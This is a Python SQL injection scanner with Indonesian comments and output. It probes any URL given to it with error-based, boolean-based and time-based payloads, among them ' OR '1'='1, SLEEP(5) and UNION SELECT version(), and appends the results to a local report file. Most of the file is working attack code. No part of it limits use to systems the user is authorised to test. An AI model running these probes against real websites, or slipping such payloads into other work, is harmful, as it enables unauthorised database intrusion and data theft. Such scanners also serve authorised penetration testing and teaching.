import urllib.request
import urllib.parse
import urllib.error
import time
import os
from datetime import datetime

# Pastikan folder doc ada
os.makedirs("doc", exist_ok=True)

def ambil_payload():
    try:
        with open("dot/payload_sqli.txt", "r", encoding="utf-8") as f:
            return [baris.strip() for baris in f if baris.strip()]
    except:
        return [
            "' OR '1'='1-- ",
            "' OR 1=1-- ",
            "' AND SLEEP(5)-- ",
            "' UNION SELECT NULL,version()-- ",
            "' ORDER BY 1-- ",
            "admin'-- "
        ]

def cek(url):
    if "?" not in url:
        print("❌ Wajib sertakan parameter, contoh: ?id=1")
        return

    payloads = ambil_payload()
    temuan = []
    print(f"\nTotal payload diuji: {len(payloads)}")
    print("-" * 40)

    # 1. Uji Error-Based
    print("\n🔍 Uji Error-Based...")
    kata_error = ["mysql", "syntax", "postgres", "ora-", "unclosed", "warning"]
    try:
        uji = f"{url}'"
        res = urllib.request.urlopen(uji, timeout=8)
        isi = res.read().decode("utf-8", errors="ignore").lower()
        for err in kata_error:
            if err in isi:
                print("✅ TERDETEKSI: Error-Based SQL Injection")
                temuan.append("Error-Based SQLi")
                break
    except Exception as e:
        if any(err in str(e).lower() for err in kata_error):
            print("✅ TERDETEKSI: Error-Based SQL Injection")
            temuan.append("Error-Based SQLi")

    # 2. Uji Boolean-Based
    print("\n🔍 Uji Boolean-Based...")
    try:
        url_benar = f"{url} AND 1=1-- "
        url_salah = f"{url} AND 1=2-- "
        res_b = urllib.request.urlopen(url_benar, timeout=8).read().decode("utf-8", errors="ignore")
        res_s = urllib.request.urlopen(url_salah, timeout=8).read().decode("utf-8", errors="ignore")
        if len(res_b) - len(res_s) > 50:
            print("✅ TERDETEKSI: Boolean-Based Blind SQLi")
            temuan.append("Boolean-Based Blind SQLi")
    except:
        pass

    # 3. Uji Time-Based
    print("\n🔍 Uji Time-Based...")
    try:
        mulai = time.time()
        urllib.request.urlopen(f"{url} AND SLEEP(5)-- ", timeout=12)
        lama = time.time() - mulai
        if lama >= 4:
            print("✅ TERDETEKSI: Time-Based Blind SQLi")
            temuan.append("Time-Based Blind SQLi")
    except:
        pass

    # Hasil akhir
    if not temuan:
        print("\n❌ Tidak ditemukan celah SQLi dasar.")
        temuan.append("Tidak ditemukan celah dasar")

    simpan_hasil(url, temuan)

def simpan_hasil(url, temuan):
    lokasi = "doc/hasil_sqli.txt"
    with open(lokasi, "a", encoding="utf-8") as f:
        f.write(f"\nWaktu: {datetime.now().strftime('%d-%m-%Y %H:%M:%S')}\n")
        f.write(f"Target URL: {url}\n")
        f.write("Hasil Deteksi:\n")
        for t in temuan:
            f.write(f"- {t}\n")
        f.write("-" * 50 + "\n")
    print(f"\n✅ Hasil otomatis disimpan ke: {lokasi}")
